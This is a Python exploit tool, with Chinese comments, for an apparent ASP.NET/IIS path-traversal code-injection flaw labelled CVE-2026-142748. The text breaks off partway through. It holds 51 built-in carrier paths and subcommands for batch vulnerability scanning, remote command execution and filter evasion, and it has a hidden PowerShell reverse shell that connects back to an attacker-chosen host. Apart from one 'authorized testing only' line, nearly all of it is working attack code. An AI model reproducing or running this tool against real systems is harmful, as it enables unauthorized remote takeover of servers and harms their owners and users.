#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
CVE-2026-142748 (NemesIIS) 一体化工具 —— 仅限授权测试

与 nday_rules/CVE-2026-142748.yaml 使用同一套构造参数（TRAV=8 / PAD=42 / BACK=14），
生成的路由与插件逐字节一致，可直接拿来做插件之外的手工验证。

**独立单文件**：51 条载体路径已经内置在脚本里（ALL_PATHS），
拷贝到任意机器、任意目录都能直接跑，不需要 yaml、不需要 nday_rules 目录。

特性：
  * 内置 51 条载体：netfx4 46（amd64 21 + x86 22 + arm64 3）+ netfx 2.0/3.5 5，顺序与 yaml 一致
  * HTTP 代理（HTTPS 经 CONNECT 隧道），支持自签名/过期/域名不匹配证书
  * --carrier 指定单条载体（编号 #4 / 目录名片段 / 全名都行），后续执行命令不用再枚举 51 条
    --skip-check 与 --carrier 配合，连那 1 条探测请求也省掉
  * 子命令：paths / check / exec / shell / rev / selfcheck
  * check 支持 -l 批量：-l targets.txt 一行一个目标，多线程扫，末尾汇总命中清单
    （命中清单里直接给 --carrier 全名，可拿去 exec/shell/rev 复用）
  * exec 两种模式，**默认两步回显（写 %TEMP% 临时文件后读回）**：
      - 默认（无需任何开关）：exec_echo_file，落一个 %TEMP%\nmsXXXXXX.txt 再短请求读回
      - --blind：单请求盲打，不落文件、不回显，只用于 Temp 不可写或不在乎输出的场景
    只有 --blind 才完全不向目标写文件

用法示例：
  python nemesiis_all.py check  -t http://10.0.0.5
  python nemesiis_all.py check  -l targets.txt --workers 20
  python nemesiis_all.py check  -l targets.txt --carrier 4 --first-hit
  python nemesiis_all.py check  -t https://10.0.0.5:8443 -p http://127.0.0.1:8080
  python nemesiis_all.py exec   -t http://10.0.0.5 -c "whoami"          # 默认两步回显
  python nemesiis_all.py exec   -t http://10.0.0.5 -c "whoami" --blind  # 盲打，不落文件、无回显
  python nemesiis_all.py exec   -t http://10.0.0.5 -c "whoami" --carrier 4 --skip-check
  python nemesiis_all.py shell  -t http://10.0.0.5 --carrier "#4"
  python nemesiis_all.py rev    -t http://10.0.0.5 -L 10.0.0.100 -P 20099
  python nemesiis_all.py rev    -t http://10.0.0.5 -L auto -P 20099 -c "whoami"
  python nemesiis_all.py paths
  python nemesiis_all.py selfcheck

已知限制（实测 IIS 8.5 + ASP.NET）：
  * path 上限约 655 字符：652 通过、662 返回 404、730 返回 400
    => 单请求回显需要 730+ 字符，放不下，所以默认走两步回显（写文件 + 读回）
  * payload 里不能出现字面量 cmd+空格+/c，会被目标直接拒(400/404)，
    必须用 Chr(32) & Chr(47) 拼出，脚本已按此实现
  * 命令里不要再追加 echo 之类的内容，目标侧会被拦
  * rev 的反弹命令放在 query 里（query 不受 path 655 限制），
    用 PowerShell -EncodedCommand 的 base64，避免 cmd 元字符 &
    | > " 参与解析；目标是直连本机回连，HTTP 代理不参与回连链路

说明：
  * 每条请求的尾巴都是随机的；同一个 URL 只会执行一次（编译缓存），
    重放抓到的包返回 500 属预期，需要重新运行脚本生成新请求
  * 目标需先确认授权
"""
import argparse
import base64
import io
import os
import random
import re
import socket
import ssl
import string
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urlsplit, quote

# ---------------------------------------------------------------------------
# 构造参数（与 nday_rules/CVE-2026-142748.yaml 完全一致，改这里等于换了 POC）
# ---------------------------------------------------------------------------
U2028 = "\u2028"          # 换行：VB 编译器视作行分隔
LQ = "\u201c"             # 弯引号：VB 字符串定界符
RQ = "\u201d"
SAFE = set(string.ascii_letters + string.digits + "-._~!'()*:,=&;@$")
TRAV = 8                  # /... 重复次数（实测必须 8）
PAD = 42                  # 填充 s 的个数（实测必须 42）
BACK = 14                 # \.. 重复次数（TRAV + 段数 + 页面段数 + 1）
PATH_BUDGET = 655         # 实测上限：path 652 通过、662 被 404、730 被 400（不是 640）
MAX_RESP = 4 * 1024 * 1024

MARKER = "qz7k3mvr9x2t"   # 与 yaml 的 conditions 一致
HERE = os.path.dirname(os.path.abspath(__file__))
# 默认不读任何外部文件；-r 显式指定时才去解析规则文件
DEFAULT_RULES = None

CARR_RE = re.compile(r"[A-Za-z0-9_]+-aspnet_webadmin_[0-9a-f]+_[0-9.]+_none_[0-9a-f]+")

# ---------------------------------------------------------------------------
# 51 条载体（与 nday_rules/CVE-2026-142748.yaml 完全同源，顺序也一致）
# 脚本自带这张表，运行时不需要任何外部文件；用 -r 才去读别的规则文件。
# ---------------------------------------------------------------------------
ALL_PATHS = [
    # r0: Server 2025 / amd64
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d",
    # r1: Server 2022 / amd64
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
    # r2: Server 2019 / amd64
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2",
    # r3: Server 2016 / amd64
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c",
    # r4: Server 2025 / x86
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
    # r5: Server 2022 / x86
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    # r6: Server 2019 / x86
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",
    # r7: Server 2016 / x86
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",
    # r8: .NET 4.8.1 amd64 (cssxn) / amd64
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75",
    # r9: 离线包 .NET 4.7.2 amd64 (待验证) / amd64
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5",
    # r10: Win8.1/2012R2 .NET 4.7.1 amd64 / amd64
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_d589038f9a88fb49",
    # r11: Win8/2012 .NET 4.8 amd64 / amd64
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_ba3d967f176c89f6",
    # r12: 离线包 .NET 4.8.1 amd64 / amd64
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
    # r13: 离线包 .NET 4.8 amd64 (待验证) / amd64
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602",
    # r14: Win7 .NET 4.8 amd64 / amd64
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",
    # r15: .NET 4.8.1 x86 (原文 PoC) / x86
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    # r16: 离线包 .NET 4.8.1 / x86
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
    # r17: 离线包 .NET 4.8 / x86
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",
    # r18: 离线包 .NET 4.7.2 / x86
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",
    # r19: 离线包 .NET 4.7.1 / x86
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",
    # r20: 离线包 .NET 4.7 / x86
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",
    # r21: 离线包 .NET 4.6.2 / x86
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",
    # r22: Win8.1/2012R2 .NET 4.8 / x86
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",
    # r23: Win8.1/2012R2 .NET 4.7.2 / x86
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",
    # r24: Win8.1/2012R2 .NET 4.7.1 / x86
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",
    # r25: Win8.1/2012R2 .NET 4.7 / x86
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",
    # r26: Win8.1/2012R2 .NET 4.6.2 / x86
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",
    # r27: Win8/2012 .NET 4.8 / x86
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",
    # r28: Win8/2012 .NET 4.7.2 / x86
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",
    # r29: Win8/2012 .NET 4.7.1 / x86
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",
    # r30: Win8/2012 .NET 4.7 / x86
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",
    # r31: Win8/2012 .NET 4.6.2 / x86
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",
    # r32: 离线包 .NET 4.8 x86 servicing / x86
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.551_none_e43af837be6f8353",
    # r33: ARM64 .NET 4.8 / arm64
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a411d0011704e1",
    # r34: ARM64 .NET 4.8.1 / arm64
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d71a83f25cbb9",
    # r35: netfx2.0 Win10 20H1+ amd64 / amd64
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_59161a44c108e994",
    # r36: netfx2.0 2016/1607 amd64 / amd64
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_4f2e7db4d0385808",
    # r37: netfx2.0 Win10 20H1+ x86 / x86
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_a0c3511bd585129a",
    # r38: netfx2.0 2016/1607 x86 / x86
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_96dbb48be4b4810e",
    # r39: netfx2.0 2012R2/8.1 x86 / x86
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_6.3.9600.16384_none_fae7ec4908907629",
    # r40: Win 8.1 / 2012 R2 离线包, 4.7.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_0d13972d879bc28a",
    # r41: Win 8.1 / 2012 R2 离线包, 4.7
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_6ce2ccfb28865649",
    # r42: 离线包, 4.6.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_1eac954140ba2ec0",
    # r43: Win 8 / 2012 离线包, 4.7.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_d9ea727b938d4397",
    # r44: Win 8 / 2012 离线包, 4.7
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_d12d0a73a17fad6c",
    # r45: Win 8 / 2012 离线包, 4.6.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_d01e399fa2734fbd",
    # r46: Win 8 / 2012 离线包, 4.7.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_b92f3d69185fdf13",
    # r47: Win 8 / 2012 离线包, 4.7.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_b4cdce7d1f5b96c5",
    # r48: Win 8 / 2012 离线包, 4.7
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_b071d561265248e8",
    # r49: Win 8 / 2012 离线包, 4.6.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_af63048d2745eb39",
    # r50: ARM64, 4.8.1 离线包
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9ee803f27e02",
]


def eprint(*a):
    print(*a, file=sys.stderr)


# ---------------------------------------------------------------------------
# 载体与 URL 构造
# ---------------------------------------------------------------------------
def load_carriers(rules_path=None):
    """返回载体列表。

    默认直接用内嵌的 ALL_PATHS（51 条），不依赖任何外部文件；
    只有显式传 -r 时，才从指定规则文件里按顺序抽取并去重。
    """
    if not rules_path:
        return list(ALL_PATHS)
    if not os.path.isfile(rules_path):
        raise SystemExit("[-] 指定的规则文件不存在: %s" % rules_path)
    txt = io.open(rules_path, encoding="utf-8", errors="replace").read()
    seen, out = set(), []
    for m in CARR_RE.finditer(txt):
        c = m.group(0)
        key = c.lower()
        if key not in seen:
            seen.add(key)
            out.append(c)
    if not out:
        raise SystemExit("[-] 规则文件里没抽到载体: %s" % rules_path)
    return out


def order_carriers(carriers, prefer_arch=None):
    """只按架构偏好做稳定微调，其余保持文件顺序。"""
    if not prefer_arch:
        return list(carriers)
    plat = [c for c in carriers if c.lower().startswith(prefer_arch)]
    rest = [c for c in carriers if not c.lower().startswith(prefer_arch)]
    return plat + rest


def enc(text):
    """按 SAFE 集做 %XX 编码，与插件 / yaml 的编码方式一致。"""
    out = []
    for ch in text:
        if ch in SAFE:
            out.append(ch)
        else:
            for b in ch.encode("utf-8"):
                out.append("%%%02X" % b)
    return "".join(out)


def vb_str(value):
    """VB 字符串字面量（用弯引号，ASCII 双引号在注入点非法）。"""
    return LQ + value + RQ


_TAIL_SEQ = [0]


def rand_tail(n=10):
    """每次唯一的小写尾巴：撞了就会命中编译缓存，不再执行。"""
    _TAIL_SEQ[0] += 1
    body = "".join(random.choice(string.ascii_lowercase) for _ in range(n - 4))
    return body + ("%04d" % (_TAIL_SEQ[0] % 10000))


def build_path(vb_lines, carrier, query="x", tail=None):
    """按 yaml 的同一模板拼 URL：/(X(A))/payload/...*8/Windows/WinSxS/<c>/default.aspx/s*42/..?\\..*14?query"""
    tail = tail or rand_tail()
    lines = [":" + RQ + ",1)", "#If P=0", "End Sub", "Shared Sub New"]
    lines += vb_lines
    lines += ["End Sub", "Sub R(__ctrl)", "#Const P=1", "#EndIf", U2028 + "'" + tail]
    payload = U2028.join(lines)
    page = "Windows/WinSxS/" + carrier + "/default.aspx"
    path = ("/(X(A))/" + enc(payload)
            + "/..." * TRAV + "/" + page
            + "/" + "s" * PAD + "/..?" + "\\.." * BACK)
    return path + "?" + query


# ---- VB 代码片段 ----------------------------------------------------------
def vb_marker():
    return ["Dim r=HttpContext.Current.Response",
            "r.Headers(" + vb_str("X-Marker") + ")=" + vb_str(MARKER),
            "r.End"]


def vb_exec_echo():
    """已废弃：单请求回显需要 ProcessStartInfo，path 至少 730 字符，
    超过目标约 655 的上限，实测稳定 400。保留仅用于上限更高的目标自测。
    """
    return ["Dim h=HttpContext.Current",
            "Dim s=New ProcessStartInfo(" + vb_str("cmd") + ",Chr(47)&" + vb_str("c ")
            + "+h.Request(" + vb_str("c") + "))",
            "s.RedirectStandardOutput=True",
            "h.Response.Write(Process.Start(s).StandardOutput.ReadToEnd())"]


def vb_cmd_prefix():
    """用 Chr(32)/Chr(47) 拼出 “cmd /c ”，不要直接写字面量。

    实测（IIS 8.5 + ASP.NET 目标）：payload 里出现字面量 cmd+空格+/c 时，
    同一长度返回 400/404；改成 Chr 拼接后返回 200 并正常执行。
    """
    return vb_str("cmd") + " & Chr(32) & Chr(47) & " + vb_str("c ")


def vb_exec_blind():
    """盲打：Shell 异步执行，不等待输出，以 HTTP 200 作为下发成功。

    只用两行、共约 630 字符，是这个目标 path 上限(≈655)内唯一能跑通的执行形状。
    命令分发统一走 Chr 拼接，避免字面量被拒。
    """
    return [
        "Shell(" + vb_cmd_prefix()
        + " & HttpContext.Current.Request.QueryString(" + vb_str("c") + "),0)",
        "HttpContext.Current.Response.End",
    ]


def vb_exec_readback(name):
    """把临时文件内容读回响应体（echo 模式的第二步）。"""
    return [
        "HttpContext.Current.Response.Write(IO.File.ReadAllText(IO.Path.GetTempPath()&"
        + vb_str(name + ".txt") + ",Text.Encoding.Default))",
        "HttpContext.Current.Response.End",
    ]


# ---------------------------------------------------------------------------
# raw socket 客户端（直连 / HTTP 代理 / HTTPS 经 CONNECT）
# ---------------------------------------------------------------------------
def _ssl_wrap(sock, hostname, verify=False):
    if verify:
        ctx = ssl.create_default_context()
    else:
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
    return ctx.wrap_socket(sock, server_hostname=hostname)


class Client:
    def __init__(self, target, proxy=None, timeout=20, verify=False, verbose=False):
        if "://" not in target:
            target = "http://" + target
        u = urlsplit(target)
        if not u.hostname:
            raise ValueError("目标格式不对: " + target)
        self.host = u.hostname
        self.tls = (u.scheme == "https")
        self.port = u.port or (443 if self.tls else 80)
        self.proxy = proxy          # (host, port) 或 None
        self.timeout = timeout
        self.verify = verify
        self.verbose = verbose
        self.carrier = None
        self.carrier_idx = (0, 0)   # (命中序号, 总数)，用于提示 --carrier 编号

    @property
    def url(self):
        return "%s://%s:%d" % ("https" if self.tls else "http", self.host, self.port)

    @property
    def host_header(self):
        default = 443 if self.tls else 80
        return self.host if self.port == default else "%s:%d" % (self.host, self.port)

    def _connect(self):
        if self.proxy is None:
            s = socket.create_connection((self.host, self.port), timeout=self.timeout)
            return _ssl_wrap(s, self.host, self.verify) if self.tls else s
        phost, pport = self.proxy
        s = socket.create_connection((phost, pport), timeout=self.timeout)
        if self.tls:
            s.sendall(("CONNECT %s:%d HTTP/1.1\r\nHost: %s:%d\r\n\r\n"
                       % (self.host, self.port, self.host, self.port)).encode("latin-1"))
            resp = b""
            while b"\r\n\r\n" not in resp:
                chunk = s.recv(4096)
                if not chunk:
                    s.close()
                    raise ConnectionError("代理 CONNECT 失败: " + resp.decode("utf-8", "replace"))
                resp += chunk
            first = resp.split(b"\r\n", 1)[0].decode("latin-1", "replace")
            if " 200" not in first:
                s.close()
                raise ConnectionError("代理拒绝 CONNECT: " + first)
            s = _ssl_wrap(s, self.host, self.verify)
        return s

    def send(self, path_qs, timeout=None):
        """path_qs 原样发送，不做规范化（.. / \\ / (X(A)) 都会被普通客户端改写）。"""
        if self.proxy is not None and not self.tls:
            line = "GET http://%s:%d%s HTTP/1.1" % (self.host, self.port, path_qs)
        else:
            line = "GET %s HTTP/1.1" % path_qs
        raw = (line + "\r\n"
               + "Host: " + self.host_header + "\r\n"
               + "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                 "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n"
               + "Accept: */*\r\n"
               + "Connection: close\r\n\r\n").encode("utf-8")
        s = self._connect()
        try:
            s.sendall(raw)
            data = b""
            while len(data) < MAX_RESP:
                try:
                    chunk = s.recv(65536)
                except socket.timeout:
                    break
                if not chunk:
                    break
                data += chunk
        finally:
            s.close()
        return self._parse(data)

    @staticmethod
    def _parse(data):
        head, _, body = data.partition(b"\r\n\r\n")
        status, headers = 0, {}
        if head.startswith(b"HTTP/"):
            lines = head.decode("latin-1", "replace").split("\r\n")
            try:
                status = int(lines[0].split()[1])
            except (IndexError, ValueError):
                pass
            for ln in lines[1:]:
                if ":" in ln:
                    k, _, v = ln.partition(":")
                    headers[k.strip().lower()] = v.strip()
        if b"transfer-encoding: chunked" in head.lower():
            out, pos = [], 0
            while pos < len(body):
                e = body.find(b"\r\n", pos)
                if e < 0:
                    break
                try:
                    size = int(body[pos:e].split(b";")[0].strip(), 16)
                except ValueError:
                    break
                if size == 0:
                    break
                out.append(body[e + 2:e + 2 + size])
                pos = e + 2 + size + 2
            body = b"".join(out)
        return status, headers, body

    # -- 载体枚举 ----------------------------------------------------------
    def resolve(self, carriers, quiet=False):
        """逐条试载体，命中即锁定。返回 bool。

        quiet=True 用于批量模式：不打印“枚举载体 / 命中”这类逐目标的过程行，
        由调用方统一汇总，避免几十个目标把屏幕刷乱。
        """
        if self.carrier:
            return True
        n = len(carriers)
        if not quiet:
            eprint("[*] 枚举载体（%d 条）... " % n)
        for i, c in enumerate(carriers, 1):
            path = build_path(vb_marker(), c)
            try:
                status, headers, _b = self.send(path)
            except Exception as e:
                if self.verbose and not quiet:
                    eprint("    [%d/%d] %s -> 连接异常 %r" % (i, n, c[:44], e))
                continue
            if status == 200 and headers.get("x-marker") == MARKER:
                self.carrier = c
                self.carrier_idx = (i, n)
                if not quiet:
                    eprint("[+] 载体: %s (%d/%d)" % (c, i, n))
                    if n > 1:   # 已经是单条指定时不必再提示复用
                        eprint("    下次可直接复用：--carrier %d --skip-check" % i)
                return True
            if self.verbose and not quiet:
                eprint("    [%d/%d] %s -> %s" % (i, n, c[:44], status))
        return False

    # -- 执行 --------------------------------------------------------------
    def exec_echo(self, command, full_names=False, timeout=None):
        """已废弃：单请求回显（path 730+，超过目标 655 上限，稳定 400）。"""
        vb = vb_exec_echo()
        path_qs = build_path(vb, self.carrier, query="c=" + quote(command, safe=""))
        status, headers, body = self.send(path_qs, timeout)
        text = body.decode("utf-8", "replace")
        return (headers.get("x-marker") == MARKER), status, text, path_qs

    def exec_echo_file(self, command, timeout=None):
        """两步回显（默认模式）：先把输出写进 %TEMP% 临时文件，再用一条短请求读回。

        返回 (ok, status, text, path_qs, dispatched)：
          dispatched=True 表示第一步已 HTTP 200，命令侧确实执行过了，
          调用方**不得再盲打一次**，否则同一条命令会执行两遍。

        注意：会在目标临时目录创建一个 nmsXXXXXX.txt（本工具自建文件），
        不触碰业务数据；命令里不需要 echo。
        """
        name = "nms%06d" % random.randint(100000, 999999)
        tgt = "C:\\Windows\\Temp\\" + name + ".txt"
        p1 = build_path(vb_exec_blind(), self.carrier,
                        query="c=" + quote(command + " > " + tgt + " 2>&1", safe=""))
        st1, _h1, _b1 = self.send(p1, timeout)
        if st1 != 200:
            return False, st1, "", p1, False
        time.sleep(1.5)
        # 每次重试都必须重新构造：URL 尾巴唯一才绕得过 ASP.NET 编译缓存，
        # 重放同一个 URL 时 .cctor 不会再跑，读回请求等于白发。
        st2, p2 = 0, ""
        for _ in range(3):
            p2 = build_path(vb_exec_readback(name), self.carrier, query="x")
            st2, _h2, b2 = self.send(p2, timeout)
            if st2 == 200:
                return True, st2, b2.decode("utf-8", "replace").replace(MARKER, "").rstrip(), p2, True
            time.sleep(0.8)
        return False, st2, "", p2, True

    def exec_blind(self, command, timeout=None):
        """盲打：Shell 异步执行，HTTP 200 即代表 payload 编译并下发成功。"""
        path_qs = build_path(vb_exec_blind(), self.carrier, query="c=" + quote(command, safe=""))
        status, _headers, _b = self.send(path_qs, timeout)
        return (status == 200), status, path_qs


# ---------------------------------------------------------------------------
# 反弹 shell（与 nemesiis.py 的 rev 同一套：监听 → 盲打下发 → 收连 → 交互）
# ---------------------------------------------------------------------------
PS_REVSHELL = ("$c=New-Object Net.Sockets.TcpClient('{host}',{port});$s=$c.GetStream();"
               "$r=New-Object IO.StreamReader($s);$w=New-Object IO.StreamWriter($s);"
               "$w.AutoFlush=$true;$w.Write('PS> ');"
               "while(($l=$r.ReadLine()) -ne $null){{$o=(iex $l 2>&1|Out-String);"
               "$w.WriteLine($o);$w.Write('PS> ')}}")


def revshell_command(lhost, lport):
    """生成目标侧要执行的反弹命令（一次 cmd /c 直接跑起来，无需回连两次）。

    为什么用 -EncodedCommand 的 base64：
      PS 脚本里有 | & > $ 这些 cmd 元字符，直接塞进 cmd /c 会被 cmd 自己解析；
      base64 后整条命令只剩 [A-Za-z0-9+/=]，不含任何 cmd 元字符，也不用加引号。
    长度：约 800 字符，走 query（query 不受 path 约 655 的上限约束）。
    """
    ps = PS_REVSHELL.format(host=lhost, port=int(lport))
    b64 = base64.b64encode(ps.encode("utf-16-le")).decode()
    return "powershell -nop -NonI -w hidden -EncodedCommand " + b64


def parse_laddr(value):
    """解析回连地址：1.2.3.4 / 1.2.3.4:4444 / auto。返回 (lhost, lport or None)。"""
    v = (value or "").strip()
    if not v:
        return "auto", None
    if v.lower() == "auto":
        return "auto", None
    if v.count(":") == 1:
        host, _, port = v.partition(":")
        if host and port.isdigit():
            return host, int(port)
    return v, None


def check_port(port):
    port = int(port)
    if not 1 <= port <= 65535:
        raise SystemExit("[-] 端口无效: %s（应为 1-65535）" % port)
    return port


def detect_lhost(t):
    """探测本机到目标的出口 IP —— 目标要反过来连这个地址。

    直接 connect 目标再读 getsockname()，走系统路由表，多网卡也是对的。
    注意：带 --proxy 时这里是到代理的出口地址，通常不是目标能访问到的地址，
    这种场景请手工用 -L 指定。
    """
    try:
        s = socket.create_connection((t.host, t.port), timeout=8)
        ip = s.getsockname()[0]
        s.close()
        if ip:
            return ip
    except Exception:
        pass
    for probe in (("8.8.8.8", 53), ("1.1.1.1", 53)):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(probe)
            ip = s.getsockname()[0]
            s.close()
            return ip
        except Exception:
            continue
    return None


def listen_and_fire(t, lhost, lport, bind="0.0.0.0", wait=90):
    """起监听 → 后台盲打下发反弹命令 → 阻塞等回连。

    返回 (conn, peer, srv)；等不到回连返回 None。
    """
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    actual = bind
    try:
        srv.bind((bind, int(lport)))
    except OSError as e:
        if bind not in ("0.0.0.0", ""):
            eprint("[!] 无法监听 %s:%d（%s），退回 0.0.0.0" % (bind, int(lport), e.strerror or e))
            srv.bind(("0.0.0.0", int(lport)))
            actual = "0.0.0.0"
        else:
            eprint("[-] 端口 %d 无法监听：%s" % (int(lport), e.strerror or e))
            eprint("    换个端口：-P <其他端口>")
            raise SystemExit(1)
    srv.listen(1)
    srv.settimeout(wait)
    print("[*] 监听 %s:%d（目标回连 %s:%d，超时 %ds）"
          % (actual, int(lport), lhost, int(lport), wait), flush=True)

    cmd = revshell_command(lhost, lport)
    eprint("[*] 反弹命令 %d 字符（走 query，不受 path 上限约束）" % len(cmd))

    def fire():
        time.sleep(0.5)
        ok, status, _p = t.exec_blind(cmd)
        print("[%s] 反弹命令下发 HTTP %d%s"
              % ("+" if ok else "-", status, "" if ok else "（未被接受，看 path 长度或字面量拦截）"),
              flush=True)

    threading.Thread(target=fire, daemon=True).start()
    try:
        conn, peer = srv.accept()
    except socket.timeout:
        srv.close()
        eprint("[-] 等不到回连：确认目标能访问 %s:%d（防火墙/网段/出向策略）" % (lhost, int(lport)))
        eprint("    也可能是 powershell 被 EDR 拦了，可先用 exec -c \"whoami\" 确认命令能跑")
        return None
    conn.settimeout(20)
    time.sleep(1.5)
    return conn, peer, srv


def _pump(conn, buf=b"", timeout=20.0):
    """读到 PS> 提示符结尾（或超时 / 对端关闭），返回累计缓冲。"""
    conn.settimeout(timeout)
    end = time.time() + timeout if timeout else None
    while not buf.endswith(b"PS> "):
        if end and time.time() > end:
            break
        try:
            d = conn.recv(8192)
        except socket.timeout:
            break
        except OSError:
            break
        if not d:
            break
        buf += d
    return buf


def run_remote(conn, cmds, timeout=20.0):
    """在已建立的 shell 上按顺序跑命令，逐条返回输出文本。"""
    outs, buf = [], _pump(conn, b"", timeout)
    for c in cmds:
        try:
            conn.sendall(c.encode("utf-8", "replace") + b"\r\n")
        except OSError as e:
            outs.append("[!] 发送失败: %r" % e)
            break
        buf = _pump(conn, b"", timeout)
        outs.append(buf.decode("utf-8", "replace"))
    return outs


def interact(conn, buf=b""):
    """交互模式：逐条命令，PS> 提示符驱动。"""
    print("[+] 交互模式：输入命令回车执行，exit 退出")
    conn.settimeout(None)
    while True:
        buf = _pump(conn, buf, None)
        if buf:
            sys.stdout.write(buf.decode("utf-8", "replace"))
            sys.stdout.flush()
            buf = b""
        try:
            line = input()
        except (EOFError, KeyboardInterrupt):
            print()
            break
        if line.strip().lower() in ("exit", "quit"):
            try:
                conn.sendall(b"exit\r\n")
            except OSError:
                pass
            break
        try:
            conn.sendall(line.encode("utf-8", "replace") + b"\r\n")
        except OSError:
            print("[!] 对端断开")
            break


# ---------------------------------------------------------------------------
# 输出
# ---------------------------------------------------------------------------
def burp_packet(client, path_qs):
    return ("GET %s HTTP/1.1\nHost: %s\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
            "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\n"
            "Accept: */*\nConnection: close\n" % (path_qs, client.host_header))


def _proxy_of(a):
    if not a.proxy:
        return None
    px = urlsplit(a.proxy if "://" in a.proxy else "http://" + a.proxy)
    if not px.hostname:
        raise SystemExit("[-] 代理格式不对: %s" % a.proxy)
    return (px.hostname, px.port or 8080)


def make_client(a, target=None):
    return Client(target or a.target, proxy=_proxy_of(a), timeout=a.timeout,
                  verify=a.verify, verbose=a.verbose)


def load_targets(path):
